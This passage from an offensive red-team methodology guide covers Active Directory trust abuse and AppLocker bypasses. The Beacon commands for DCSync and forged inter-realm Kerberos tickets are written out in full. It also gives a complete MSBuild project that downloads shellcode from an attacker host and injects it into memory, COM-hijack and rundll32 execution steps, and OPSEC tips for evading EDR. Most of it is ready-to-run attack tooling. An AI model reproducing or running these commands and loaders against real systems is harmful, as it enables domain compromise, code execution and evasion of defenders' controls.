beacon> ldapsearch (samAccountType=805306369) --attributes samAccountName --dn DC=partner,DC=com --hostname [trusted-domain]
```

- [ ] Obtain the inter-realm key by DCSync of the trust account

```bash
beacon> dcsync [domain] [DOMAIN]\[TRUST-ACCOUNT]$
```

- [ ] Forge an inter-realm TGT using Rubeus `silver` (trusts default to RC4)

```powershell
C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe silver /user:[user] /domain:[DOMAIN] /sid:<trusted-domain-SID> /id:<user-RID> /groups:513,<group-RIDs> /service:krbtgt/[trusted-domain] /rc4:<inter-realm-NTLM> /nowrap
```

- [ ] Request a service ticket in the foreign domain using the inter-realm TGT

```bash
beacon> execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe asktgs /service:cifs/par-jmp-1.[trusted-domain] /dc:par-dc-1.[trusted-domain] /ticket:<inter-realm-TGT-base64> /nowrap
```

- [ ] Verify access to the foreign domain

```bash
beacon> ls \\par-jmp-1.[trusted-domain]\c$
```


| Rubeus `silver` Parameter | Description |
| --- | --- |
| `/user` | Username to impersonate |
| `/domain` | FQDN of the trusted domain (your domain) |
| `/sid` | SID of the trusted domain |
| `/id` | RID of the impersonated user |
| `/groups` | RIDs of the user's domain groups (must be accurate) |
| `/service` | `krbtgt/` |
| `/rc4` | NTLM hash of the inter-realm key |


#### OPSEC


- Trusts use RC4 encryption by default, so an RC4 inter-realm ticket is normal behavior and does not stand out.
- When forging tickets offline, ensure the user's group memberships are correct — incorrect RIDs will cause authentication failures or raise suspicion. Use Rubeus `/ldap` parameter for online forging to auto-populate groups.


### 18.5 Outbound Trusts


An outbound trust means your domain trusts the foreign domain. You are against the direction of access and cannot access the foreign domain by design. LDAP queries to the foreign domain fail with error `49` (invalid credentials) because the KDC returns `KDC_ERR_S_PRINCIPAL_UNKNOWN` with no referral attempted.


However, the trust account provides a foothold. The trusting domain stores a copy of the inter-realm key in its TDO. By extracting this key and requesting a TGT as the trust account in the trusted domain, you gain Domain Users-equivalent access. The trust account's `primaryGroupID` is 513 (Domain Users), granting baseline enumeration privileges without explicit group membership.


#### Methodology


- [ ] Confirm the outbound trust (`trustDirection: 2`)

```bash
beacon> ldapsearch (objectClass=trustedDomain)
```

- [ ] Get the TDO's `objectGUID`

```bash
beacon> ldapsearch (objectClass=trustedDomain) --attributes name,objectGUID
```

- [ ] DCSync the TDO using its GUID to extract the inter-realm key

```bash
beacon> mimikatz lsadump::dcsync /domain:[trusted-domain] /guid:{<TDO-objectGUID>}
```

- [ ] Request a TGT as the trust account in the trusted domain

```bash
beacon> execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe asktgt /user:PARTNER$ /domain:[DOMAIN] /dc:[dc] /rc4:<inter-realm-NTLM> /nowrap
```

- [ ] Inject the TGT and enumerate the trusted domain

```bash
beacon> ldapsearch (objectClass=domain) --dn DC=[domain-component],DC=[tld] --attributes name,objectSid --hostname [domain]
```

- [ ] Hunt for privilege escalation paths: kerberoastable accounts, ASREProastable users, ADCS misconfigurations, RBCD opportunities

```bash
beacon> execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe kerberoast /domain:[domain] /dc:[dc] /nowrap
```


| DCSync Output Field | Meaning |
| --- | --- |
| `[Out]` | Current inter-realm key |
| `[Out-1]` | Previous inter-realm key (same as current if trust is less than 30 days old) |
| `rc4_hmac_nt` | NTLM hash to use with Rubeus `asktgt` |
| `aes256_hmac` | AES256 hash (available but RC4 is default for trusts) |


#### 18.5.1 Alternate Key Extraction


The inter-realm key can also be dumped directly from DC memory using `lsadump::trust /patch`, but this performs memory patching on the domain controller, which is extremely risky. DCSync via the TDO's GUID is the safer approach.


#### OPSEC


- DCSync of the TDO generates replication traffic (event 4662) from a non-DC source — this is detectable but far less damaging than patching LSASS on a domain controller.
- The trust account TGT grants only Domain Users access — further escalation depends on finding vulnerabilities (Kerberoast, ADCS, RBCD) in the foreign domain.
- If credentials for a user in the trusted domain are obtained through other means, `make_token` with their credentials bypasses the need for trust account abuse entirely.


## 19. AppLocker


**AppLocker** is a Windows application control technology that prevents users from running unapproved executables, scripts, installers, and packaged apps. Policies are defined by administrators and deployed via GPO or Intune, each containing enforcement rules with a permission (allow/deny), a target user or group, and a condition (publisher, path, or file hash).


### 19.1 Policy Overview


AppLocker rules are grouped into four collections, each covering a set of file extensions. Windows ships default rules that are broad enough to allow anything in `%PROGRAMFILES%` and `%WINDIR%` for all users, plus a blanket allow for local administrators.


| Rule Collection | Extensions | Default Allow Paths |
| --- | --- | --- |
| Executable | `.exe`, `.com` | `%PROGRAMFILES%\*`, `%WINDIR%\*`, `*` (Admins) |
| Installer | `.msi`, `.msp`, `.mst` | Any publisher, `%WINDIR%\Installer\*`, `*.*` (Admins) |
| Script | `.ps1`, `.bat`, `.cmd`, `.vbs`, `.js` | `%PROGRAMFILES%\*`, `%WINDIR%\*`, `*` (Admins) |
| Packaged App | `.appx` | Any publisher (signed) |


DLL rules exist but are rarely enforced due to performance overhead. When DLL enforcement is disabled, arbitrary DLLs can be loaded freely via `rundll32` or COM objects.


### 19.2 Enumeration


Enumerating the active policy is a prerequisite for finding bypasses. Rules can be read from two locations: the local registry of a protected machine, or remotely from the GPO in SYSVOL.


#### Methodology


- [ ] Query local registry for applied rule collections

```powershell
Get-ChildItem "HKLM:Software\Policies\Microsoft\Windows\SrpV2"
```

- [ ] Drill into a specific collection (e.g. Exe) to read individual rules as XML

```powershell
Get-ChildItem "HKLM:Software\Policies\Microsoft\Windows\SrpV2\Exe"
```

- [ ] Parse the effective policy in a readable format using the native cmdlet

```powershell
$policy = Get-AppLockerPolicy -Effective
$policy.RuleCollections
```

- [ ] Enumerate remotely by locating the AppLocker GPO and downloading `Registry.pol`: Download the policy file from the GPO path

```powershell
ldapsearch (objectClass=groupPolicyContainer) --attributes displayName,gPCFileSysPath
```


```powershell
download \\[domain]\SysVol\[domain]\Policies\{GPO-GUID}\Machine\Registry.pol
```

- [ ] Parse the downloaded `.pol` file offline

```powershell
Parse-PolFile -Path .\Registry.pol
```



   Check whether DLL enforcement is enabled (look for a `Dll` subkey with `EnforcementMode`):
    ```powershell
Get-ChildItem "HKLM:Software\Policies\Microsoft\Windows\SrpV2\Dll"
```

   Confirm PowerShell language mode on the target:
    ```powershell
$ExecutionContext.SessionState.LanguageMode
```



#### OPSEC


- Registry reads via `Get-ChildItem` are permitted under Constrained Language Mode and generate minimal telemetry.
- Remote GPO enumeration uses LDAP and SMB reads against SYSVOL — standard domain traffic that blends with normal operations.


### 19.3 Writable Path Bypass


The default rules allow execution from anywhere under `%WINDIR%\*`. Several subdirectories within `C:\Windows` are writable by standard users, making them natural bypass locations for dropping and executing payloads.


| Writable Path | Notes |
| --- | --- |
| `C:\Windows\Tasks` | Common drop location; writable by Users |
| `C:\Windows\Temp` | Writable by Users; frequently monitored |
| `C:\Windows\tracing` | Less monitored than Temp |
| `C:\Windows\System32\spool\PRINTERS` | Writable by Users |
| `C:\Windows\System32\spool\SERVERS` | Writable by Users |
| `C:\Windows\System32\spool\drivers\color` | Writable by Users |


Custom rules with overly permissive wildcards are another common weakness. A rule like `*\App-V\*` allows execution from any directory named `App-V` regardless of its parent path — an attacker can create that folder anywhere writable.


#### Methodology


- [ ] Enumerate writable directories under `C:\Windows`

```powershell
Get-Acl C:\Windows\Tasks | fl
```

- [ ] Check with `icacls` for alternative ACL enumeration

```bash
icacls C:\Windows\Tasks
```

- [ ] Copy a payload into a writable allowed path and execute

```powershell
copy payload.exe C:\Windows\Tasks\payload.exe
C:\Windows\Tasks\payload.exe
```

- [ ] For lateral movement via `psexec`, the service binary lands in `C:\Windows` by default — AppLocker allows it

```powershell
jump psexec64 target.[domain] smb
```


#### OPSEC


- Dropping files to disk creates forensic artifacts — prefer in-memory execution where possible.
- `C:\Windows\Temp` is a high-visibility location for EDR file-write monitoring; less common paths like `spool\drivers\color` draw less attention.


### 19.4 LOLBAS Bypass


**Living Off The Land Binaries, Scripts, and Libraries** (LOLBAS) are Microsoft-signed executables that ship with Windows and reside in trusted paths. Because they satisfy default AppLocker path and publisher rules, they can execute arbitrary code without triggering policy violations.


#### Methodology


- [ ] Create a `.csproj` file containing inline C# for MSBuild execution

```xml
<Project ToolsVersion="4.0" xmlns="http://schemas.microsoft.com/developer/msbuild/2003">
  <Target Name="MSBuild">
    <MSBuildTest/>
  </Target>
  <UsingTask TaskName="MSBuildTest" TaskFactory="CodeTaskFactory"
    AssemblyFile="C:\Windows\Microsoft.Net\Framework\v4.0.30319\Microsoft.Build.Tasks.v4.0.dll">
    <Task>
      <Code Type="Class" Language="cs">
        <![CDATA[
          using System;
          using Microsoft.Build.Framework;
          using Microsoft.Build.Utilities;
          public class MSBuildTest : Task, ITask {
            public override bool Execute() {
              Console.WriteLine("Hello World");
              return true;
            }
          }
        ]]>
      </Code>
    </Task>
  </UsingTask>
</Project>
```

- [ ] Execute the project file via MSBuild

```bash
C:\Windows\Microsoft.NET\Framework\v4.0.30319\Msbuild.exe project.csproj
```

- [ ] Adapt the inline C# to a shellcode loader (download and inject shellcode from a remote host)

```csharp
byte[] shellcode;
using (var client = new WebClient()) {
  client.BaseAddress = "http://attacker.com";
  shellcode = client.DownloadData("beacon.bin");
}
var hMemory = VirtualAlloc(IntPtr.Zero, (uint)shellcode.Length, 0x3000, 0x40);
Marshal.Copy(shellcode, 0, hMemory, shellcode.Length);
CreateThread(IntPtr.Zero, 0, hMemory, IntPtr.Zero, 0, IntPtr.Zero);
```


#### 19.4.1 Complete MSBuild Shellcode Loader


- [ ] Full `.csproj` that downloads and injects shellcode via MSBuild

```xml
<Project ToolsVersion="4.0" xmlns="http://schemas.microsoft.com/developer/msbuild/2003">
  <Target Name="MSBuild">
    <MSBuildTest/>
  </Target>
  <UsingTask TaskName="MSBuildTest" TaskFactory="CodeTaskFactory"
    AssemblyFile="C:\Windows\Microsoft.Net\Framework\v4.0.30319\Microsoft.Build.Tasks.v4.0.dll">
    <Task>
      <Reference Include="System.Net" />
      <Code Type="Class" Language="cs">
        <![CDATA[
          using System;
          using System.Net;
          using System.Runtime.InteropServices;
          using Microsoft.Build.Framework;
          using Microsoft.Build.Utilities;

          public class MSBuildTest : Task, ITask {
            [DllImport("kernel32.dll")]
            static extern IntPtr VirtualAlloc(IntPtr lpAddress, uint dwSize,
              uint flAllocationType, uint flProtect);
            [DllImport("kernel32.dll")]
            static extern IntPtr CreateThread(IntPtr lpThreadAttributes, uint dwStackSize,
              IntPtr lpStartAddress, IntPtr lpParameter, uint dwCreationFlags, IntPtr lpThreadId);
            [DllImport("kernel32.dll")]
            static extern uint WaitForSingleObject(IntPtr hHandle, uint dwMilliseconds);

            public override bool Execute() {
              byte[] shellcode;
              using (var client = new WebClient()) {
                client.BaseAddress = "http://[attacker-ip]";
                shellcode = client.DownloadData("beacon.bin");
              }
              var hMemory = VirtualAlloc(IntPtr.Zero, (uint)shellcode.Length, 0x3000, 0x40);
              Marshal.Copy(shellcode, 0, hMemory, shellcode.Length);
              var hThread = CreateThread(IntPtr.Zero, 0, hMemory, IntPtr.Zero, 0, IntPtr.Zero);
              WaitForSingleObject(hThread, 0xFFFFFFFF);
              return true;
            }
          }
        ]]>
      </Code>
    </Task>
  </UsingTask>
</Project>
```


#### OPSEC


- MSBuild execution from a non-developer workstation is anomalous — EDR and SIEM rules commonly flag it.
- The LOLBAS project catalogs hundreds of binaries; check `lolbas-project.github.io` for alternatives when MSBuild is blocked.


### 19.5 DLL Execution


DLL enforcement is rarely enabled because Microsoft warns of performance degradation. When disabled, `rundll32` can load and call exported functions from any DLL on disk, bypassing all other rule collections.


#### Methodology


- [ ] Confirm DLL rules are not enforced (no `EnforcementMode` under the Dll subkey)

```powershell
Get-ChildItem "HKLM:Software\Policies\Microsoft\Windows\SrpV2\Dll"
```

- [ ] Execute a Beacon DLL payload via `rundll32` using the `StartW` export

```bash
C:\Windows\System32\rundll32.exe http_x64.dll,StartW
```


#### OPSEC


- `rundll32` loading a DLL from a user-writable path is a well-known detection signal — pair with a legitimate-looking filename and path.
- Beacon DLL exports (`StartW`, `DllMain`) can be renamed in the Artifact Kit under `src-main/dllmain.def` to avoid signature matches.


### 19.6 Constrained Language Mode


When AppLocker is active, PowerShell automatically drops from **FullLanguage** to **ConstrainedLanguage** mode. This blocks access to most .NET APIs, prevents `Add-Type` with arbitrary C#, and restricts `New-Object` to a limited set of approved types. Direct API invocation via `[System.Console]::WriteLine()` and similar patterns will fail.


#### Methodology


- [ ] Verify language mode restrictions

```powershell
$ExecutionContext.SessionState.LanguageMode
```

- [ ] Escape CLM using an unmanaged PowerShell runspace (Beacon's `powerpick` does this automatically)

```powershell
powerpick $ExecutionContext.SessionState.LanguageMode
```

- [ ] Escape CLM via MSBuild by creating a PowerShell runspace in inline C#

```csharp
using (var runspace = RunspaceFactory.CreateRunspace()) {
  runspace.Open();
  using (var posh = PowerShell.Create()) {
    posh.Runspace = runspace;
    posh.AddScript("$ExecutionContext.SessionState.LanguageMode");
    var results = posh.Invoke();
    Console.WriteLine(string.Join(Environment.NewLine,
      results.Select(r => r.ToString()).ToArray()));
  }
}
```

- [ ] Abuse COM objects that remain available under CLM — register a custom COM class pointing to a DLL

```powershell
[System.Guid]::NewGuid()
New-Item -Path 'HKCU:Software\Classes\CLSID' -Name '{GUID}'
New-Item -Path 'HKCU:Software\Classes\CLSID\{GUID}' -Name 'InprocServer32' -Value 'C:\Users\user\bypass.dll'
New-ItemProperty -Path 'HKCU:Software\Classes\CLSID\{GUID}\InprocServer32' -Name 'ThreadingModel' -Value 'Both'
New-Item -Path 'HKCU:Software\Classes' -Name 'AppLocker.Bypass' -Value 'AppLocker Bypass'
New-Item -Path 'HKCU:Software\Classes\AppLocker.Bypass' -Name 'CLSID' -Value '{GUID}'
```

- [ ] Instantiate the custom COM object to load the DLL into the PowerShell process

```powershell
New-Object -ComObject AppLocker.Bypass
```


#### 19.6.1 Complete COM CLM Bypass Script


- [ ] Full COM object registration and instantiation to escape CLM

```powershell
# Generate a GUID for the COM class
$guid = [System.Guid]::NewGuid()

# Register the COM class in HKCU pointing to a custom DLL
New-Item -Path 'HKCU:Software\Classes\CLSID' -Name "{$guid}"
New-Item -Path "HKCU:Software\Classes\CLSID\{$guid}" -Name 'InprocServer32' -Value 'C:\Users\user\bypass.dll'
New-ItemProperty -Path "HKCU:Software\Classes\CLSID\{$guid}\InprocServer32" -Name 'ThreadingModel' -Value 'Both'

# Create a human-readable ProgID mapped to the CLSID
New-Item -Path 'HKCU:Software\Classes' -Name 'AppLocker.Bypass' -Value 'AppLocker Bypass'
New-Item -Path 'HKCU:Software\Classes\AppLocker.Bypass' -Name 'CLSID' -Value "{$guid}"

# Instantiate — loads the DLL into the PowerShell process
New-Object -ComObject AppLocker.Bypass

# Cleanup
Remove-Item -Path "HKCU:Software\Classes\CLSID\{$guid}" -Recurse
Remove-Item -Path 'HKCU:Software\Classes\AppLocker.Bypass' -Recurse
```


#### OPSEC


- COM object registration writes to `HKCU\Software\Classes\CLSID` — these keys persist and are visible to forensic analysis. Clean up after use.
- `powerpick` spawns an unmanaged runspace inside the Beacon process, avoiding `powershell.exe` entirely — preferred over MSBuild for stealth.
- The custom COM DLL must export at least one function; use `DllMain` with `DLL_PROCESS_ATTACH` to trigger execution on load.


